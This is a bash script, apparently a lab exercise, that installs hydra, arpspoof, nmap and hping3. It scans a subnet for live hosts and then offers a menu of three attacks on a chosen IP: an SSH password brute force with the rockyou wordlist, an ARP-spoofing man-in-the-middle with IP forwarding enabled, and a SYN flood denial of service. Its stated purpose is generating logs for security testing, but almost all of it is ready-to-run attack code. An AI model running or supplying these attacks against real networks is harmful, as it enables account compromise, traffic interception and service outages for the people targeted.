#!/bin/bash
ORANGE='\033[38;5;208m'
echo -e "${ORANGE}"
function show_banner() {
    echo "   _____ _               _             "
    echo "  / ____| |             | |            "
    echo " | |    | |__   ___  ___| | _____ _ __ "
    echo " | |    | '_ \ / _ \/ __| |/ / _ \ '__|"
    echo " | |____| | | |  __/ (__|   <  __/ |   "
    echo "  \_____|_| |_|\___|\___|_|\_\___|_|   "
    echo
    echo "          By: Rotem Bacal"
    echo
}
show_banner

root_check=$(whoami)
if [ "$root_check" != "root" ]; then
    echo "[!] Please run the script as root, exiting..."
    exit 1
fi

echo "[*] This script will launch 3 types of network attacks: Brute Force, MiTM and Denial of service in order to generate logs for cyber security testing purposes."
echo ""
echo "[!] A new log file in the /var/log path will be created."
echo ""
echo "The log file is: checker.log"
echo ""
read -p "[*] Press enter to continue..."
clear

logfile="/var/log/checker.log"
echo "[*] Checking if the log file already exists..."
echo ""
if [  -f $logfile  ]; then
echo "[+] checker.log already exists, skipping file creation"
else
echo "[*] Creating log file..."
touch /var/log/checker.log
echo "[+] Successfully created log file"
echo ""
fi
read -p "[*] Press enter to continue..."
clear

function tools_check() {
    echo "[!] Required tools: Hydra, ArpSpoof, nmap, and hping3"
    echo ""
    echo "[*] Checking if the required tools are installed..."
    for tool in hydra arpspoof nmap hping3; do
        check=$(command -v $tool)
        if [ -z "$check" ]; then
            echo "[!] The tool $tool is not installed! installing..."
            apt install -y $tool &>/dev/null
            echo "[+] Successfully installed $tool"
        else
            echo "[+] The tool $tool is installed"
        fi
    done
}
tools_check
sleep 3
clear

while true; do
    read -p "[*] Enter your network subnet in order to scan for live hosts (eg: X.X.X.X/YY): " subnet
    subnet_check=$(echo $subnet | grep ^[0-9] | tr './' '\n' | wc -l)
    if [ "$subnet_check" -ne 5 ]; then
        echo "[-] Invalid subnet range, please try again..."
    else
        echo "[+] Your subnet range is: $subnet"
        break
    fi
done
echo ""
echo "[*] Scanning for live hosts..."
nmap $subnet -sn -oN /home/kali/Desktop/live_hosts.txt > /dev/null 2>&1
echo ""
live_hosts=$(grep -i "nmap scan report for" /home/kali/Desktop/live_hosts.txt | awk '{print $NF}')
echo "[+] Scan complete, live hosts:"
for host in $live_hosts; do
    echo "- $host"
done
echo ""
read -p "[*] Press enter to continue..."
clear

function brute_force() {
    while true; do
        read -p "Enter the IP address of a live host you want to target: " hydra_target
        echo ""
        hydra_check=$(echo $hydra_target | grep ^[0-9] | tr '.' '\n' | wc -l)
        if [ "$hydra_check" -ne 4 ]; then
            echo "[-] Invalid IP address, please try again..."
            echo ""
        else
            echo "[+] Your target: $hydra_target"
            echo ""
            break
        fi
    done
    echo "Checking if rockyou.txt is extracted..."
    if [ -f /usr/share/wordlists/rockyou.txt.gz ]; then
    echo ""
        echo "[!] rockyou.txt is not extracted! extracting..."
        gunzip /usr/share/wordlists/rockyou.txt.gz
        echo ""
        echo "[+] rockyou.txt has been extracted"
        else
        echo ""
        echo "[+] rockyou.txt is already extracted"
    fi
    passlist="/usr/share/wordlists/rockyou.txt"
    while true; do
    echo ""
        read -p "Enter the user name you want to target: " target_user
        if [ -z "$target_user" ]; then
        echo ""
            echo "[!] Please enter a target user"
        else
        echo ""
            echo "Your target user: $target_user"
            break
        fi
    done
    echo "[!] Launching brute force attack on $hydra_target"
    echo "[`date '+%Y-%m-%d %H:%M:%S'`] Brute Force attack started on $hydra_target (user: $target_user)" >> "$logfile"
    hydra -l "$target_user" -P "$passlist" ssh://"$hydra_target" 2>/dev/null | grep -i "host:" >> "$logfile"
    echo "[+] Brute force attack complete. Results saved in $logfile"
    echo "[`date '+%Y-%m-%d %H:%M:%S'`] Brute Force attack ended on $hydra_target" >> "$logfile"
}

function mitm() {
    while true; do
        read -p "Enter the IP address of a live host you want to target: " mitm_target
        mitm_check=$(echo $mitm_target | grep ^[0-9] | tr '.' '\n' | wc -l)
        if [ "$mitm_check" -ne 4 ]; then
            echo "[-] Invalid IP address, please try again..."
        else
            echo "Your target: $mitm_target"
            break
        fi
    done

    default_gateway=$(ip route | grep "default via" | awk '{print $3}')
    echo "Your default gateway is: $default_gateway"

    echo "[*] Enabling IP forwarding..."
    echo '1' > /proc/sys/net/ipv4/ip_forward
    echo "[+] IP forwarding enabled"

    echo "[!] Launching ARP spoofing attack between $mitm_target and $default_gateway"
    echo "[*] Press Ctrl + C to stop the attack at any time"
    echo "[`date '+%Y-%m-%d %H:%M:%S'`] MiTM attack started on $mitm_target (gateway: $default_gateway)" >> "$logfile"
    arpspoof -i eth0 -t $mitm_target $default_gateway >> "$logfile"
    echo "[+] MiTM attack has stopped. Results saved in $logfile"
    echo "[`date '+%Y-%m-%d %H:%M:%S'`] MiTM attack ended on $mitm_target" >> "$logfile"
}

function dos() {
    while true; do
        read -p "Enter the IP address of a live host you want to target: " dos_target
        dos_check=$(echo $dos_target | grep ^[0-9] | tr '.' '\n' | wc -l)
        if [ "$dos_check" -ne 4 ]; then
            echo "[-] Invalid IP address, please try again..."
        else
            echo "Your target: $dos_target"
            break
        fi
    done

    echo "[!] Launching SYN flood DoS attack on $dos_target (port 80)"
    echo "[*] Press Ctrl + C to stop the attack at any time"
    echo "[`date '+%Y-%m-%d %H:%M:%S'`] DoS attack started on $dos_target (port 80)" >> "$logfile"
    hping3 -S --flood $dos_target > /dev/null 2>&1
    echo "[+] DoS attack has stopped. Results saved in $logfile"
    echo "[`date '+%Y-%m-%d %H:%M:%S'`] DoS attack ended on $dos_target" >> "$logfile"
}

while true; do
   echo "[*] Available Attacks:"
echo "1) Brute Force attack:    Attempt to brute force SSH login using hydra"
echo "2) MiTM (Man in the middle):     Launch ARP spoofing attack using arpspoof"
echo "3) DoS (Denial of Service):     Flood a target with SYN packets using hping3"
echo "4) Exit"
echo ""
    read -p "Choose an attack (1-4): " choice

    case $choice in
        1)
            echo ""
            echo "[+] You chose Brute Force"
            echo ""
            brute_force
            ;;
        2)
            echo ""
            echo "[+] You chose MiTM"
            echo ""
            mitm
            ;;
        3)
            echo ""
            echo "[+] You chose DoS"
            echo ""
            dos
            ;;
        4)
        echo ""
            echo "[+] Exiting... Have a good day!"
            break
            ;;
        *)
        echo ""
            echo "[-] Invalid option. Please choose between 1-4."
            ;;
    esac

    echo ""
    read -p "[*] Press enter to continue..."
    clear
done
